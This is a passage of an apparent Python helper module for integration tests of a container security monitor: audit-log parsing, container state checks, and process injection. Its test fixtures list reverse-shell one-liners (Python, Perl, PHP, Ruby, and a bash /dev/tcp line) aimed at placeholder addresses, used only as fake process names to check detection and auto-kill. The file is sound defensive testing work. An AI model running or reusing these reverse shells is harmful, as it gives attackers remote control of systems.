"""Shared helpers for the security-monitoring integration tests
(tests/security_monitoring): container state, audit-log threat events,
process injection, and shared test inputs."""

import contextlib
import hashlib
import json
import os
import re
import subprocess
import tempfile
import time
from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest

from support.helpers import container_config_get, container_prefix, exec_status


def get_container_name_from_workspace(workspace, slot=1):
    """Generate expected container name from workspace path.

    Matches Go implementation in internal/session/naming.go:
    - Generates SHA256 hash of absolute workspace path
    - Takes first 8 hex characters
    - Format: <this run's prefix><hash>-<slot>
    """
    # Get absolute path (normalize like Go does)
    abs_path = os.path.abspath(workspace)
    # Generate SHA256 hash and take first 8 characters
    hash_digest = hashlib.sha256(abs_path.encode()).hexdigest()[:8]
    # Container name format: <prefix><workspace-hash>-<slot>
    return f"{container_prefix()}{hash_digest}-{slot}"


def get_container_state(name):
    """Get container state."""
    result = subprocess.run(
        ["incus", "list", name, "--format=json"],
        capture_output=True,
        text=True,
        timeout=10,
    )
    if result.returncode != 0:
        return "Unknown"
    containers = json.loads(result.stdout)
    # `incus list <name>` matches by prefix (it also lists e.g. <name>-forensics-*),
    # so pick the exact name.
    match = [c for c in containers if c.get("name") == name]
    return match[0].get("status", "Unknown") if match else "Unknown"


def container_absent(name):
    """True when the container does not exist (was deleted), as opposed to a
    stopped or frozen container that still exists.

    A killed container is stopped AND deleted by the responder (killContainer:
    StopContainerQuiet + `incus delete`), so its terminal state is *absent* from
    `incus list`, not a non-Running status. Auto-kill tests poll on this rather
    than accepting "Stopped"/"Frozen"/"Unknown": auto-PAUSE freezes a container
    without deleting it, so a kill test that accepted "Frozen" would pass even if
    auto-kill had silently degraded to auto-pause.
    """
    result = subprocess.run(
        ["incus", "list", name, "--format=json"],
        capture_output=True,
        text=True,
        timeout=10,
    )
    if result.returncode != 0:
        return False
    try:
        containers = json.loads(result.stdout)
    except json.JSONDecodeError:
        return False
    # Prefix match: a forensic copy (<name>-forensics-*) must not count.
    return not any(c.get("name") == name for c in containers)


def _print_incus_state(name):
    """Print the Incus view of a container: its exact-name `incus list` row
    and its `incus info` output. A lane's first launch unpacks the image
    into the storage pool, so a start wait can expire while the container
    is still being created; the state tells that apart from a failed
    launch. Never raises: it runs exactly when Incus is slow, and the
    caller's failure path must still run. `incus list` matches by prefix,
    so keep only the exact-name row."""
    print(f"=== Incus state for {name} ===")
    try:
        listing = subprocess.run(
            ["incus", "list", name, "--format=json"],
            capture_output=True,
            text=True,
            timeout=10,
        )
        if listing.returncode != 0:
            print(f"incus list failed: {listing.stderr.strip()}")
        else:
            rows = [c for c in json.loads(listing.stdout) if c.get("name") == name]
            print(f"incus list: {json.dumps(rows) if rows else 'no exact-name row'}")
    except (subprocess.TimeoutExpired, OSError, ValueError) as exc:
        print(f"incus list failed: {exc}")
    try:
        info = subprocess.run(
            ["incus", "info", name],
            capture_output=True,
            text=True,
            timeout=10,
        )
        print(f"incus info:\n{info.stdout.strip()}\n{info.stderr.strip()}")
    except (subprocess.TimeoutExpired, OSError) as exc:
        print(f"incus info failed: {exc}")
    print(f"=== End Incus state for {name} ===")


def wait_for_container_running(name, timeout=60):
    """Wait for container to reach Running state with retries.

    Returns True if container is Running, False if it never reached Running
    within the timeout period; on timeout it prints the Incus state so the
    caller's "did not start" failure shows what the container was doing.

    Timeout is 60s (was 30s): on the heavily-parallel monitoring lanes a
    `coi shell` first-boot occasionally needs >30s, which surfaced as an
    intermittent "Container ... did not start" failure that passed on re-run.
    """
    for _ in range(timeout):
        state = get_container_state(name)
        if state == "Running":
            return True
        time.sleep(1)
    _print_incus_state(name)
    return False


def append_sudoers_line(container_name):
    """Write a HIGH auth-log threat (sudo "not in the sudoers file") to the
    container's /var/log/auth.log.

    The line makes coi freeze the container, and an `incus exec` the freeze
    catches mid-command never returns, so it is given up after 10 seconds: the
    callers check the container's state themselves."""
    with contextlib.suppress(subprocess.TimeoutExpired):
        subprocess.run(
            [
                "incus",
                "exec",
                container_name,
                "--",
                "bash",
                "-c",
                "mkdir -p /var/log && "
                "echo 'Jun  5 12:00:01 coi sudo: hacker is not in the sudoers file. "
                "This incident will be reported.' >> /var/log/auth.log",
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=10,
            check=False,
        )


def _day_of(name, stem):
    """The YYYY-MM-DD day of a day-file name, or None if the name is not a
    day file of stem: the name must be <stem>.<YYYY-MM-DD>.jsonl with a real
    date (the same rule as Go's auditfile.ParseDayName)."""
    prefix = stem + "."
    if not name.startswith(prefix) or not name.endswith(".jsonl"):
        return None
    day = name[len(prefix) : -len(".jsonl")]
    if not re.fullmatch(r"\d{4}-\d{2}-\d{2}", day):
        return None
    try:
        datetime.strptime(day, "%Y-%m-%d")
    except ValueError:
        return None
    return day


def audit_log_files(container_name, nft=False, home=None):
    """The existing audit log files of container, in read order: the legacy
    single-file log first, then the per-day files oldest first. With nft, the
    nft monitor's <container>-nft files. home overrides the real home for
    tests that run coi with HOME pointed at a temp dir."""
    base = Path(home) if home is not None else Path.home()
    stem = f"{container_name}-nft" if nft else container_name
    audit_dir = base / ".coi" / "audit"
    files = []
    legacy = audit_dir / f"{stem}.jsonl"
    if legacy.exists():
        files.append(legacy)
    days = []
    for path in audit_dir.glob(f"{stem}.*.jsonl"):
        day = _day_of(path.name, stem)
        if day is not None:
            days.append((day, path))
    files.extend(path for _, path in sorted(days))
    return files


def remove_audit_logs(container_name, home=None):
    """Delete every audit log file of container: the legacy single file and
    its day files."""
    for path in audit_log_files(container_name, home=home):
        path.unlink(missing_ok=True)


def audit_entry_line(days_ago, title):
    """One legacy audit-log record line dated `days_ago` days before now, with its
    "timestamp" inside the 64-byte prefix coi clean scans to date a line."""
    ts = (datetime.now(UTC) - timedelta(days=days_ago)).strftime("%Y-%m-%dT%H:%M:%SZ")
    return f'{{"timestamp":"{ts}","title":"{title}"}}'


# Audit-retention test inputs: entries older than a 30-day retention, and an mtime
# past coi clean's 10-minute fresh window for a legacy log.
AUDIT_AGED_DAYS = 40
AUDIT_FRESH_WINDOW_PAST_SEC = 2 * 60 * 60


def write_legacy_audit_log(path, lines, mtime_age_sec):
    """Write `lines` to the legacy single-file audit log at path and set its mtime
    `mtime_age_sec` in the past, so coi clean treats it as not freshly written."""
    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("".join(line + "\n" for line in lines))
    old = time.time() - mtime_age_sec
    os.utime(path, (old, old))


def read_audit_records(log_paths):
    """Every JSON-object record of the audit logs at log_paths, in file order.
    A missing log yields nothing; blank lines, lines that are not JSON and JSON
    that is not an object are skipped."""
    records = []
    for log_path in log_paths:
        if not log_path.exists():
            continue
        with open(log_path) as f:
            for line in f:
                try:
                    record = json.loads(line)
                except json.JSONDecodeError:
                    continue
                if isinstance(record, dict):
                    records.append(record)
    return records


def get_threat_events(container_name, nft=False):
    """Get threat events from audit log. With nft, also from the nft monitor's
    log (<container>-nft files), which sees a packet the firewall rejects."""
    log_paths = audit_log_files(container_name)
    if nft:
        log_paths += audit_log_files(container_name, nft=True)
    return _read_threat_events(log_paths)


def get_nft_threat_events(container_name):
    """Get threat events from the nft monitor's log (<container>-nft files) only."""
    return _read_threat_events(audit_log_files(container_name, nft=True))


def get_policy_records(container_name):
    """Get coi's policy decision records (category "policy") from the audit log."""
    return [
        r
        for r in read_audit_records(audit_log_files(container_name))
        if r.get("category") == "policy"
    ]


def find_policy_record(records, point, action, resource=None):
    """The first policy record with this evidence.policy point, action and,
    if given, resource; None if there is none."""
    for r in records:
        policy = r.get("evidence", {}).get("policy", {})
        if (
            policy.get("point") == point
            and r.get("action") == action
            and (resource is None or policy.get("resource") == resource)
        ):
            return r
    return None


def _read_threat_events(log_paths):
    """Threat events of the audit logs at log_paths, in file order. Policy records
    share a threat event's shape but are decisions, not threats."""
    return [
        event
        for event in read_audit_records(log_paths)
        if "level" in event and event.get("category") != "policy"
    ]


def poll_network_threats(container_name, max_wait=45, match=None):
    """Poll the audit log for `network`-category threats, up to max_wait seconds.

    Network detection reads /proc/<init-pid>/net/* on a poll cycle, so a threat
    can take several cycles to appear — a single fixed sleep races it. With match,
    only threats whose description contains it count. Returns the list of network
    threats (possibly empty if none appeared within the budget).
    """
    return wait_for_threats(
        container_name,
        lambda e: (
            e.get("category") == "network" and (match is None or match in e.get("description", ""))
        ),
        max_wait,
    )


def hold_script(container_name, script, *args, prefix=()):
    """Run python3 script args... in the container in the background, to hold
    sockets open while the monitor polls. Returns the Popen; terminate it.
    prefix wraps the python3 command, e.g. `docker run -i ... <image>`.

    The script goes in on stdin, not as `python3 -c`: the process monitor flags
    a `python3 -c` command line that names a socket or tcp/udp as a reverse
    shell (critical, auto-kill).

    stderr goes to a temp file (holder.stderr_file), not /dev/null: a failed
    `incus exec` (e.g. "Instance is frozen" after an auto-pause) or a python
    traceback then names the cause of a later socket assertion."""
    # a+ not w+: _holder_stderr seeks the shared offset; O_APPEND keeps holder writes at the end.
    stderr_file = tempfile.TemporaryFile(mode="a+", errors="replace")  # noqa: SIM115 - closed with the process
    holder = subprocess.Popen(
        ["incus", "exec", container_name, "--", *prefix, "python3", "-", *args],
        stdin=subprocess.PIPE,
        stdout=subprocess.DEVNULL,
        stderr=stderr_file,
        text=True,
    )
    holder.stderr_file = stderr_file
    holder.stdin.write(script)
    holder.stdin.close()
    return holder


def _holder_stderr(holder):
    """Tail of a holder's captured stderr (see hold_script), "" when absent."""
    stream = getattr(holder, "stderr_file", None)
    if stream is None:
        return ""
    try:
        stream.seek(0)
        return stream.read().strip()[-500:]
    except (OSError, ValueError):
        return ""


def find_container_cgroup_path(container_name: str) -> str | None:
    """The container's cgroup v2 directory, read from its init process's
    /proc/<pid>/cgroup (Incus names it lxc.payload.<name>, incus.payload/<name>,
    ... depending on the version, so guessing the name is unreliable).
    A trailing systemd scope (init.scope) is dropped, so the result is the
    container's root cgroup."""
    result = subprocess.run(
        ["incus", "query", f"/1.0/instances/{container_name}/state"],
        capture_output=True,
        text=True,
        timeout=10,
    )
    if result.returncode != 0:
        return None
    pid = json.loads(result.stdout).get("pid", 0)
    if not pid:
        return None
    try:
        with open(f"/proc/{pid}/cgroup") as fh:
            lines = fh.read().splitlines()
    except OSError:
        return None
    rel = next((line[3:] for line in lines if line.startswith("0::")), None)
    if not rel:
        return None
    path = "/sys/fs/cgroup" + rel
    if path.endswith(".scope"):
        path = os.path.dirname(path)
    return path if os.path.isdir(path) else None


def container_read_bytes(container_name):
    """Total bytes the container's cgroup has read (rbytes summed over the
    devices in io.stat), or None when the cgroup cannot be read."""
    path = find_container_cgroup_path(container_name)
    if path is None:
        return None
    try:
        stat = Path(path, "io.stat").read_text()
    except OSError:
        return None
    total = 0
    for field in stat.split():
        if field.startswith("rbytes="):
            total += int(field.split("=", 1)[1])
    return total


def wait_for_reads_to_settle(container_name, min_wait=15, quiet_secs=5, max_wait=120):
    """Wait until the container's startup reads are over: at least min_wait
    seconds, then until its cgroup has read under 5 MB a second for quiet_secs
    seconds in a row, up to max_wait seconds. A test that measures an I/O
    threshold calls wait_for_io_detection first, which watches the monitor's
    own window; this watches the cgroup, so the tool loading at startup
    (Claude Code's binary alone is ~400 MB) is not mistaken for the I/O
    under test."""
    deadline = time.monotonic() + max_wait
    time.sleep(min_wait)
    quiet = 0
    last = container_read_bytes(container_name)
    while quiet < quiet_secs and time.monotonic() < deadline:
        time.sleep(1)
        now = container_read_bytes(container_name)
        if now is not None and last is not None and now - last < 5 * 1024 * 1024:
            quiet += 1
        else:
            quiet = 0
        last = now


def is_high_filesystem_threat(event):
    """A HIGH-severity filesystem threat, as the large file-read and
    file-write detectors log it."""
    return event.get("level") == "high" and event.get("category") == "filesystem"


def no_startup_io_threat(container_name):
    """Whether the container reached the test's starting line clean: not
    Frozen and no HIGH filesystem threat logged yet. A test that measures an
    I/O threshold asserts this right before its own I/O: a start-up burst
    that froze the container or raised a threat would make the test pass on
    that threat instead of its own I/O."""
    if get_container_state(container_name) == "Frozen":
        return False
    return not [e for e in get_threat_events(container_name) if is_high_filesystem_threat(e)]


def wait_for_frozen(container_name, max_wait=45):
    """Poll until the container is Frozen (auto-paused), up to max_wait
    seconds. Returns whether it froze."""
    deadline = time.monotonic() + max_wait
    while time.monotonic() < deadline:
        if get_container_state(container_name) == "Frozen":
            return True
        time.sleep(1)
    return get_container_state(container_name) == "Frozen"


def container_io_stat(container_name, workspace=None):
    """The container cgroup's io.stat, and the mount holding workspace when
    given, for a failure message about an I/O threshold."""
    mount = ""
    if workspace is not None:
        result = subprocess.run(
            ["findmnt", "-T", str(workspace), "-o", "TARGET,SOURCE,FSTYPE"],
            capture_output=True,
            text=True,
            check=False,
        )
        mount = f"\n--- workspace mount ---\n{result.stdout or result.stderr}"
    path = find_container_cgroup_path(container_name)
    if path is None:
        return "\n(container cgroup not found)" + mount
    try:
        stat = Path(path, "io.stat").read_text()
    except OSError as e:
        stat = f"(unreadable: {e})"
    return f"\n--- {path}/io.stat ---\n{stat or '(empty)'}" + mount


def start_direct_read(container_name, path):
    """Start `dd iflag=direct` of path in the container, in the background (the
    monitor may freeze the container mid-read). direct_read_output reports it.

    Ubuntu 26.04's dd is uutils', which fails such a read on GitHub's runners
    on AWS with "IO error: Invalid input" (their root disk takes no O_DIRECT
    buffer it gets), so the read never happens; GNU dd, gnudd there, works."""
    log = tempfile.TemporaryFile(mode="w+")  # noqa: SIM115 - closed with the process
    proc = subprocess.Popen(
        [
            "incus",
            "exec",
            container_name,
            "--",
            "sh",
            "-c",
            # iflag=direct bypasses the page cache, so the read reaches the disk
            'exec "$(command -v gnudd || echo dd)" if="$1" of=/dev/null bs=1M iflag=direct',
            "sh",
            path,
        ],
        stdout=log,
        stderr=subprocess.STDOUT,
    )
    proc.log = log
    return proc


def direct_read_output(proc):
    """The exit status and output of a start_direct_read, for a failure message."""
    status = "still running" if proc.poll() is None else f"exit {proc.returncode}"
    proc.log.seek(0)
    return f"\n--- dd ({status}) ---\n{proc.log.read() or '(no output)'}"


def cleanup_container(name, coi_binary, env=None, timeout=30, capture_output=False):
    """Force cleanup container."""
    subprocess.run(
        [coi_binary, "container", "delete", name, "--force"],
        timeout=timeout,
        capture_output=capture_output,
        check=False,
        env=env,
    )


# Issue #842 parametrize inputs.
# (slot, faked-command-line) — benign interpreter one-liners that MUST NOT be killed:
# they contain colons (PATH, dict/JSON literals, timestamps) but no network endpoint.
BENIGN_ONELINERS = [
    (
        70,
        "source /home/code/.claude/shell-snapshots/snapshot-bash-1.sh 2>/dev/null || true "
        "&& export PATH=/usr/local/bin:/usr/bin:/bin && python3 -c print({'result': 2 + 2})",
    ),
    (71, "python -c import json; print(json.dumps({'ok': 1}))"),
    (72, "perl -e print scalar localtime, qq{ time: done\\n}"),
    (73, "ruby -e puts({a: 1, b: 2}).inspect"),
    (74, "php -r echo date('H:i:s');"),
]


# (slot, faked-command-line) — real reverse shells that MUST still be killed.
# Each carries a genuine network indicator (socket keyword / IP / host:port).
MALICIOUS_ONELINERS = [
    (
        75,
        'python3 -c import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.1",4444))',
    ),
    (
        76,
        'perl -e use Socket;$i="10.0.0.1";$p=4444;'
        'socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"))',
    ),
    (77, 'php -r $s=fsockopen("10.0.0.1",4444);exec("/bin/sh -i <&3 >&3 2>&3");'),
    (78, 'ruby -rsocket -e f=TCPSocket.open("10.0.0.1",4444)'),
]


# ------------------------------------------------------------------ #
# Shared helpers for the #842 parametrized tests                      #
# ------------------------------------------------------------------ #


def reap_process(proc):
    """Terminate a `coi shell` and wait for it to actually exit, escalating to
    SIGKILL. A bare terminate() is fire-and-forget: the shell's own teardown
    can still be running when the next test starts its container, starving it
    (coi#529: a log-rotation test got zero events this way)."""
    proc.terminate()
    try:
        proc.wait(timeout=15)
    except subprocess.TimeoutExpired:
        proc.kill()
        try:
            proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            pass


def start_shell(test_workspace, coi_binary, slot, extra_args=()):
    """Start a monitored `coi shell` in the given slot, wait until Running, and
    let the monitoring baseline stabilize. Returns (container_name, proc)."""
    proc = subprocess.Popen(
        [
            coi_binary,
            "shell",
            "--workspace",
            test_workspace,
            "--slot",
            str(slot),
            "--debug",
            *extra_args,
        ],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    container_name = (
        get_container_name_from_workspace(test_workspace).rsplit("-", 1)[0] + f"-{slot}"
    )
    try:
        if not wait_for_container_running(container_name):
            pytest.fail(f"Container {container_name} did not start")
        # Let the monitoring baseline stabilize before injecting.
        time.sleep(10)
    except BaseException:
        # The caller never sees proc when the start fails.
        reap_process(proc)
        raise
    return container_name, proc


def inject_faked_process(container_name, wrapped, seconds=30):
    """Spawn a long-lived process inside the container whose argv[0] is exactly
    `wrapped`, so the host-side monitor reads it from /proc/<pid>/cmdline.

    `seconds` is how long it lives: a test that resumes the container wants it
    gone before the monitor looks again, because a frozen process does not
    count down while it is paused."""
    subprocess.Popen(
        [
            "incus",
            "exec",
            container_name,
            "--",
            "bash",
            "-c",
            f"exec -a {json.dumps(wrapped)} sleep {seconds}",
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )


def forensic_copies(container_name):
    """List <container>-forensics-* containers (name,status CSV rows)."""
    result = subprocess.run(
        ["incus", "list", "--format", "csv", "-c", "ns", f"{container_name}-forensics-"],
        capture_output=True,
        text=True,
        timeout=30,
    )
    return [row for row in result.stdout.strip().splitlines() if row]


def trigger_critical_and_wait_kill(coi_binary, test_workspace, slot, kill_timeout=35):
    """Start a shell, trigger a CRITICAL threat, wait up to kill_timeout seconds
    for the auto-kill. Returns (proc, container_name, killed)."""
    proc = subprocess.Popen(
        [coi_binary, "shell", "--workspace", test_workspace, "--slot", str(slot), "--debug"],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    container_name = (
        get_container_name_from_workspace(test_workspace).rsplit("-", 1)[0] + f"-{slot}"
    )
    try:
        if not wait_for_container_running(container_name):
            pytest.fail(f"Container {container_name} did not start")
        time.sleep(10)  # let the monitoring baseline stabilize
        subprocess.Popen(
            [
                "incus",
                "exec",
                container_name,
                "--",
                "bash",
                "-c",
                "exec -a 'bash -i >& /dev/tcp/1.1.1.1/4444' sleep 30",
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        time.sleep(5)
        killed = False
        for _ in range(kill_timeout):
            time.sleep(1)
            if container_absent(container_name):
                killed = True
                break
    except BaseException:
        # The caller never sees proc when the start fails.
        reap_process(proc)
        raise
    return proc, container_name, killed


# Ordinary agent commands that resemble reverse-shell patterns and were, at
# some point, flagged CRITICAL (auto-kill) or HIGH (auto-pause). Reviews of
# #856/#857 reproduced each one; they must all leave the container running.
AGENT_COMMANDS_NOT_REVERSE_SHELLS = [
    # Writing a Kubernetes manifest with an exec probe and a TCP probe (the
    # agent's Bash tool puts the whole heredoc in argv).
    "bash -c cat > k8s.yaml <<EOF\nlivenessProbe:\n  exec:\n    command: [true]\n"
    "readinessProbe:\n  tcpSocket:\n    port: 8080\nEOF",
    # Searching code/docs for the detector's own pattern strings.
    "grep -rn /dev/tcp/ docs",
    'rg -n "/dev/tcp/" internal/',
    'rg -n "exec:" internal/',
    'rg -n "tcp:|exec:" src/',
    # Probing the agent's own local services.
    "bash -c </dev/tcp/localhost/5432",
    "bash -c </dev/tcp/127.1/8080",
    # Waiting for a local service whose port comes from a variable.
    "bash -c until echo > /dev/tcp/localhost/$PORT; do sleep 1; done",
    "bash -c until (</dev/tcp/127.0.0.1/${PORT:-8080}) 2>/dev/null; do sleep 1; done",
    # Running a project script with an -i flag; loading a non-socket IO module.
    "./scripts/setup.sh -i",
    "perl -MIO::File -e print 1",
    # Interpreter one-liners touching a local dev server or a unix socket path.
    "python3 -c import urllib.request; "
    'print(urllib.request.urlopen("http://127.0.0.1:8000/health").status)',
    'python3 -c import os; print(os.path.exists("/var/run/docker.sock"))',
]


def inject_literal_process(container_name, cmdline, seconds=60):
    """Spawn a long-lived process inside the container whose argv[0] is EXACTLY
    `cmdline`, so the host-side monitor reads it from /proc/<pid>/cmdline.

    The command line is passed as $0 of the inner shell instead of being
    spliced into the script, so quotes, `$`, `<` and newlines in it reach the
    monitor verbatim rather than being interpreted by bash first.
    """
    subprocess.Popen(
        [
            "incus",
            "exec",
            container_name,
            "--",
            "bash",
            "-c",
            f'exec -a "$0" sleep {seconds}',
            cmdline,
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )


# Proves every needle on stdin (NUL-separated) by comparing it to argv[0], the
# first NUL-terminated field of /proc/<pid>/cmdline, of each process. Besides
# bash builtins it only runs `cat` and `rm`, so it needs nothing beyond coreutils
# in the image. It echoes the index of each needle it did not find, one per line,
# and exits 1 when any is missing. The needles come from stdin into a temp file,
# never from the probe's own argv, so the probe cannot match the injection it
# looks for.
_PROCESS_PROOF = r"""
cat >/tmp/.coi-e2e-needles.$$
miss=0
i=0
while IFS= read -r -d '' needle; do
  found=
  for f in /proc/[0-9]*/cmdline; do
    first=
    IFS= read -r -d '' first <"$f" 2>/dev/null || [ -n "$first" ] || continue
    [ "$first" = "$needle" ] && { found=1; break; }
  done
  [ -n "$found" ] || { echo "$i" >&2; miss=1; }
  i=$((i + 1))
done </tmp/.coi-e2e-needles.$$
rm -f /tmp/.coi-e2e-needles.$$
exit $miss
"""


def wait_for_literal_processes(container_name, cmdlines, timeout=30):
    """Poll until the container shows a process whose argv[0] is exactly each of
    `cmdlines`; return the ones never seen, empty when all started: the proof
    that the injected commands ran. One exec proves a whole batch, so proving N
    commands adds one poll to the test's clock, not N.

    argv[0] only, compared whole: a needle that is a single word (e.g. `cat`) or
    one line of a multi-line command would otherwise match the wrapper `bash`
    before its `exec`. Callers inject full command lines."""
    needles = "\0".join(cmdlines) + "\0"
    order = list(cmdlines)
    deadline = time.monotonic() + timeout
    while True:
        missing = order
        try:
            run = subprocess.run(
                ["incus", "exec", container_name, "--", "bash", "-c", _PROCESS_PROOF],
                input=needles,
                capture_output=True,
                text=True,
                timeout=15,
            )
        except subprocess.TimeoutExpired:
            # A container frozen while the exec runs: the client waits for it
            # forever, and a probe that never returned proves nothing.
            run = None
        if run is not None:
            if run.returncode == 0:
                return []
            # rc 1 is the probe's own "not all found", and it names the missing
            # ones by index; any other code, or rc 1 with no index (a frozen
            # container: the exec fails and prints an Error line), means the
            # probe did not run, which proves nothing either.
            if run.returncode == 1:
                found_missing = [
                    order[int(i)] for i in run.stderr.split() if i.isdigit() and int(i) < len(order)
                ]
                if found_missing:
                    missing = found_missing
        if time.monotonic() >= deadline:
            return [c for c in order if c in set(missing)]
        time.sleep(1)


def container_failure_context(container_name):
    """Failure-message tail for a command-proof that failed: the container
    state and the threat events so far. A false HIGH freezes the container,
    which makes every later exec fail; without this the freeze masks the
    false positive the test exists to catch."""
    events = get_threat_events(container_name)
    listing = "\n".join(
        f"  {e.get('level')} {e.get('category')}: {e.get('description')}" for e in events
    )
    return (
        f"container state: {get_container_state(container_name)}; threat events so far:\n{listing}"
    )


def exec_proved(coi_binary, container_name, cmd, proof, timeout=30, label=""):
    """Run `cmd` in the container and prove it ran, before the caller reads the
    audit log. The command runs through `exec_status`, so `proof(rc, out)` sees
    the command's own exit status: None when the command did not run at all.
    `proof` returns None when the command is proven, and the reason it is not
    otherwise; that reason is reported with the command, its output, the
    container state and the threat events so far, so a false HIGH that froze
    the container during the command still reads as the false positive it is.
    `label` prefixes the message (the mode of a parametrized test).

    An exec that never returns is unproven too: a container frozen mid-exec
    makes the Incus client wait forever, and a bare TimeoutExpired would be all
    the failure said."""
    try:
        rc, out = exec_status(coi_binary, container_name, cmd, timeout=timeout)
    except subprocess.TimeoutExpired:
        rc, out = None, f"the exec did not return within {timeout} s"
    reason = proof(rc, out)
    if reason is not None:
        pytest.fail(
            f"{label}{reason} (rc={rc}): {cmd!r}\n{out}\n"
            + container_failure_context(container_name)
        )


def which_check_proved(rc, out):
    """The `proof` for `which nc`: `exec_status` reads the command's own exit
    status, and `which` exits 0 when nc is in the image and 1 when it is not,
    so only those two codes prove the check ran. Any other code, or None,
    means `which` itself did not run: a missing `which` echoes 127, an
    unexecutable one 126, a killed one its signal code."""
    if rc not in (0, 1):
        return "the nc check did not run"
    return None


def script_ran_proved(marker, name="the script"):
    """The `proof` for a script that prints `marker` on its way through: it ran
    when it exited 0 (a missing script exits non-zero), and it ran to its end when
    the marker is in its output."""

    def proof(rc, out):
        if rc != 0:
            return f"{name} did not exit 0"
        if marker not in out:
            return f"{name} did not run to its end"
        return None

    return proof


def disk_space_warnings(container_name):
    return [
        e
        for e in get_threat_events(container_name)
        if e.get("level") == "warning"
        and e.get("category") == "filesystem"
        and (e.get("evidence") or {}).get("disk_space") is not None
    ]


def monitor_snapshots(container_name):
    """The monitor snapshot records of the container's audit log, in order.
    A snapshot is a record with a "processes" key; threat events and policy
    records have none."""
    return [s for s in read_audit_records(audit_log_files(container_name)) if "processes" in s]


def disk_space_snapshots(container_name):
    """/tmp usage and collection errors of each monitor snapshot in the audit log."""
    return [
        {
            "timestamp": s.get("timestamp"),
            "tmp_used_percent": (s.get("filesystem") or {}).get("tmp_used_percent"),
            "tmp_total_mb": (s.get("filesystem") or {}).get("tmp_total_mb"),
            "errors": s.get("errors"),
        }
        for s in monitor_snapshots(container_name)
    ]


def network_snapshots(container_name):
    """Remote addresses of each monitor snapshot whose network collection had
    no error, in audit-log order."""
    return [
        {c.get("remote_addr") for c in (s.get("network") or {}).get("connections") or []}
        for s in monitor_snapshots(container_name)
        if not any(err.startswith("network:") for err in s.get("errors") or [])
    ]


def io_snapshots(container_name):
    """Per-poll read and write MB of each monitor snapshot in the audit log,
    one line per snapshot (timestamp, total_read_mb, total_write_mb), the last
    40 at most, for a failure message about an I/O threshold."""
    lines = [
        f"{s.get('timestamp')} {(s.get('filesystem') or {}).get('total_read_mb')} "
        f"{(s.get('filesystem') or {}).get('total_write_mb')}"
        for s in monitor_snapshots(container_name)
    ]
    header = "\n--- monitor I/O snapshots (timestamp total_read_mb total_write_mb) ---\n"
    return header + "\n".join(lines[-40:])


def wait_for_io_detection(container_name, threshold_mb, max_wait=90):
    """Poll the audit log until the monitor's I/O start-up window has closed,
    up to max_wait seconds, and return whether it did. The window opens on the
    monitor's baseline sample and closes at the first later poll whose read
    and write are both at or under threshold_mb (or 30 s after the baseline),
    and large read and write threats are suppressed while it is open, so a
    test that measures an I/O threshold waits here before its I/O. The
    monitor also treats a poll over its rate threshold as loud; the fixtures'
    1000 MB/s rates are unreachable at these amounts and poll intervals."""
    deadline = time.monotonic() + max_wait
    while time.monotonic() < deadline:
        snapshots = [
            s
            for s in monitor_snapshots(container_name)
            if (s.get("filesystem") or {}).get("available")
        ]
        for s in snapshots[1:]:
            fs = s.get("filesystem") or {}
            if (
                fs.get("total_read_mb", 0) <= threshold_mb
                and fs.get("total_write_mb", 0) <= threshold_mb
            ):
                return True
        time.sleep(1)
    return False


def fill_tmp(container_name, name, size_mb):
    result = subprocess.run(
        [
            "incus",
            "exec",
            container_name,
            "--",
            "dd",
            "if=/dev/zero",
            f"of=/tmp/{name}",
            "bs=1M",
            f"count={size_mb}",
        ],
        capture_output=True,
        text=True,
        timeout=60,
    )
    assert result.returncode == 0, f"could not fill /tmp: {result.stderr}"


def tmp_size_mb(container_name, timeout=30):
    """Size of the container's /tmp in MB, once the boot-time tmpfs is mounted."""
    total_mb = 0
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        df = subprocess.run(
            ["incus", "exec", container_name, "--", "df", "-BM", "--output=size", "/tmp"],
            capture_output=True,
            text=True,
            timeout=10,
        )
        fields = df.stdout.split()
        if df.returncode == 0 and len(fields) == 2:
            total_mb = int(fields[1].rstrip("M"))
            if total_mb <= 64:
                break
        time.sleep(1)
    return total_mb


def run_exec_pattern_test(
    test_workspace,
    coi_binary,
    slot: int,
    pattern_name: str,
    exec_a_arg: str,
):
    """Verify a proc_event exec pattern fires using exec -a on a sleep process.

    Uses exec -a to set argv[0] of sleep to the given signature string so that
    PROC_EVENT_EXEC fires with the right cmdline without requiring the actual
    binary to be installed in the container.
    """
    config = """
[network]
mode = "open"

[monitoring]
enabled = true
auto_pause_on_high = false
auto_kill_on_critical = false
poll_interval_sec = 1
file_read_threshold_mb = 500
file_read_rate_mb_per_sec = 1000
process_count_threshold = 9999
process_spawn_rate_threshold = 9999
"""
    with monitored_shell(test_workspace, coi_binary, slot, config) as (container_name, _):
        # exec -a sets argv[0] of sleep to the suspicious signature so the
        # proc_event watcher sees the right cmdline without needing the binary.
        # PROC_EVENT_EXEC fires once per execve; the proc-connector subscription
        # may not be active yet while the daemon is still starting under CI load,
        # so a single exec can be missed. Re-fire on a short cadence inside the
        # poll loop — each launch is a fresh execve, guaranteeing one fires after
        # the subscription is active. sleep 5 (not 10) keeps re-fired processes
        # from piling up while still living long enough for the daemon to read
        # /proc after the exec event.
        def fire():
            subprocess.Popen(
                [
                    "incus",
                    "exec",
                    container_name,
                    "--",
                    "bash",
                    "-c",
                    f"exec -a '{exec_a_arg}' sleep 5",
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )

        fire()

        proc_events = []
        events = []
        for i in range(40):
            events = get_threat_events(container_name)
            proc_events = [
                e
                for e in events
                if e.get("category") == "proc_event"
                and e.get("evidence", {}).get("proc_event", {}).get("pattern") == pattern_name
            ]
            if proc_events:
                break
            if i % 3 == 2:
                fire()
            time.sleep(1)

        assert len(proc_events) > 0, (
